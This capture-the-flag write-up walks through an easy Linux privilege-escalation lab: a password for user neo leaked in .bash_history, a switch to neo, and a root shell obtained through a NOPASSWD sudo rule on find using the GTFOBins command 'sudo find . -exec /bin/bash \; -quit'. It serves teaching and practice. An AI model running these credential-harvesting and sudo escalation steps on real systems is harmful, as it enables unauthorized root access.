* **Difficulty**: Easy
* **Categories**: History Files, SUDO, GTFOBins
* **Description**: .bash_history leaks password information for another user. That user can execute a GTFOBin as root via SUDO.
* **Author**: malwaredetective

After logging in, we start by enumerating files in the home directory and discover that our `.bash_history` file  isn't empty.

```bash
hacker@root-crawler-level-5:~$ ls -la
total 36
drwxr-x--- 1 hacker hacker 4096 Jun 21 20:37 .
drwxr-xr-x 1 root   root   4096 Jun 21 20:37 ..
-rw------- 1 hacker hacker   49 Jun 21 20:37 .bash_history
-rw-r--r-- 1 hacker hacker  220 Mar 31  2024 .bash_logout
-rw-r--r-- 1 hacker hacker 3771 Mar 31  2024 .bashrc
drwx------ 2 hacker hacker 4096 Jun 21 20:37 .cache
-rw-r--r-- 1 hacker hacker  807 Mar 31  2024 .profile
drwxr-xr-x 2 hacker hacker 4096 Jun 17 17:14 .ssh
```

Reviewing it, we discover that the previous user might have accidently exposed another users credentials.

```bash
hacker@root-crawler-level-5:~$ cat .bash_history
ls -la
whoami
su hackersRUNonCOFFEE!
su neo
exit
```

We continue our enumeration by checking for other users, confirming that a user named `neo` exists.

```bash
hacker@root-crawler-level-5:~$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
systemd-timesync:x:996:996:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:100:101::/nonexistent:/usr/sbin/nologin
systemd-resolve:x:995:995:systemd Resolver:/:/usr/sbin/nologin
sshd:x:101:65534::/run/sshd:/usr/sbin/nologin
hacker:x:1001:1001::/home/hacker:/bin/bash
neo:x:1002:1002::/home/neo:/bin/bash
```

We successfully pivot into neo's account with the credentials `neo:hackersRUNonCOFFEE!`.

```bash
hacker@root-crawler-level-5:~$ su neo
Password:
neo@root-crawler-level-5:/home/hacker$ id
uid=1002(neo) gid=1002(neo) groups=1002(neo)
```

Checking for SUDO rights with `sudo -l`, we discover that `neo` can run the `/usr/bin/find` as root:

```bash
neo@root-crawler-level-5:~$ sudo -l
Matching Defaults entries for neo on root-crawler-level-5:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User neo may run the following commands on root-crawler-level-5:
    (ALL) NOPASSWD: /usr/bin/find
```

Cross-referencing this entry with https://gtfobins.github.io/gtfobins/find/, we discover that we can easily escalate our privileges with this single command: `sudo find . -exec /bin/bash \; -quit`.

```bash
neo@root-crawler-level-5:/home/hacker$ sudo find . -exec /bin/bash \; -quit
root@root-crawler-level-5:/home/hacker# id
uid=0(root) gid=0(root) groups=0(root)
```


